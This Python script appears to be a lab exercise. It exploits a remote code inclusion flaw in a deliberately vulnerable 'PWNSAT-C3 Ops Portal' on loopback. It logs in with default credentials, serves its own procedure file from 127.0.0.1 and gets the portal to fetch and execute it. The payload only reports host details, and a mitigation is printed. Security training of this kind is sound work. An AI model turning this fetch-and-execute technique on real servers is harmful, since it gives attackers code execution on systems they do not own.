#!/usr/bin/env python3
"""Exercise 10: the procedures page runs whatever it is pointed at, including
a URL.

Lab exercise against your own PWNSAT-C3 Ops Portal on loopback.

backend/ops_portal/station.py, help_page(): procedure pages are station
scripts that render themselves by calling emit(), and the location comes
from the query string. An http:// location is fetched and executed, so the
station runs code chosen by whoever asked for the page.

To keep the demonstration contained, this script serves its own procedure
from 127.0.0.1 and the procedure only reports where it is running. That is
enough to show the boundary was crossed; nothing else is touched.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import http.server
import re
import threading
import urllib.parse
import urllib.request

LAB_DEFAULT = "http://127.0.0.1:8000"

# A procedure page, in the format the station expects: it calls emit(). The
# difference is that it computes what it emits, which a document cannot do.
PROCEDURE = b"""import os, sys, platform
emit("<h2>Procedure executed by the station</h2>")
emit("<p>python %s on %s, pid %d, user %s</p>" % (
    platform.python_version(), platform.system(), os.getpid(),
    os.environ.get("USER", "?")))
"""


class Server(http.server.BaseHTTPRequestHandler):
    def do_GET(self):  # noqa: N802 - http.server's interface
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(PROCEDURE)))
        self.end_headers()
        self.wfile.write(PROCEDURE)

    def log_message(self, *args):
        pass


def sign_in(target: str, user: str, password: str):
    jar = http.cookiejar.CookieJar()
    client = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    form = urllib.parse.urlencode({"username": user, "password": password}).encode()
    client.open(f"{target}/ops/login", form, timeout=10).read()
    return client


def render(client, target: str, page: str) -> str:
    query = urllib.parse.urlencode({"page": page})
    with client.open(f"{target}/ops/help?{query}", timeout=15) as response:
        body = response.read().decode("utf-8", "replace")
    panels = re.findall(r'<div class="panel">(.*?)</div>', body, re.S)
    text = html.unescape(re.sub(r"<[^>]+>", " ", panels[-1] if panels else ""))
    return " ".join(text.split())


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--target", default=LAB_DEFAULT)
    parser.add_argument("--user", default="operator")
    parser.add_argument("--password", default="pwnsat")
    parser.add_argument("--listen", type=int, default=8099,
                        help="loopback port for the procedure (default 8099)")
    args = parser.parse_args()

    client = sign_in(args.target, args.user, args.password)
    print(f"[*] signed in as {args.user}")
    print(f"[*] stored procedure: {render(client, args.target, 'overview.py')[:70]}... (intended use)")

    httpd = http.server.HTTPServer(("127.0.0.1", args.listen), Server)
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{args.listen}/procedure.py"
    print(f"[*] serving a procedure of our own at {url}")

    out = render(client, args.target, url)
    httpd.shutdown()

    if "executed by the station" not in out:
        print(f"[-] the station did not run it: {out[:120]}")
        return 1
    print(f"[+] the station fetched it and ran it: {out}")
    print()
    print("[*] mitigation: never take a code location from a request. Procedures")
    print("    are data, not code: render them from a fixed directory with a")
    print("    template engine that cannot execute statements, and never fetch")
    print("    one over the network because a parameter said so.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
